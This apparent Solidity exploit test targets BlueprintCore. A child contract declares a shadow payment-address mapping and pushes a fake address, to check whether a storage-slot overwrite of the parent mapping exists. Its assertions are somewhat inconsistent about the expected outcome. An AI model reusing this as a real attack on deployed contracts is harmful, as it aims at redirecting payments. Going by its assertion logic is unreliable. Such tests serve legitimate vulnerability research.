// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../../src/BlueprintCore.sol";

contract ShadowChild_256_L01_r2 is BlueprintCore {
    mapping(string => address[]) public shadowPaymentAddressesMp;

    function attack(address fake) external returns (uint256 beforeLen, uint256 afterLen) {
        beforeLen = paymentAddressesMp(PAYMENT_KEY).length;
        shadowPaymentAddressesMp[PAYMENT_KEY].push(fake);
        afterLen = paymentAddressesMp(PAYMENT_KEY).length;
    }
}

contract Exploit_256_L01_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        ShadowChild_256_L01_r2 child = new ShadowChild_256_L01_r2();
        (uint256 beforeLen, uint256 afterLen) = child.attack(address(0xBEEF));

        // The attack claims a child mapping at the same slot overwrites the parent mapping.
        // If the vulnerability existed, the parent getter would now return length 1.
        assertEq(beforeLen, 0, "parent mapping unexpectedly non-empty before");
        assertEq(afterLen, 1, "shadowing did not overwrite parent mapping");

        // Also verify the real deployed blueprint is unaffected by the child's write.
        uint256 realLen = blueprint.paymentAddressesMp(blueprint.PAYMENT_KEY()).length;
        assertEq(realLen, 1, "real blueprint mapping was not overwritten");
    }
}

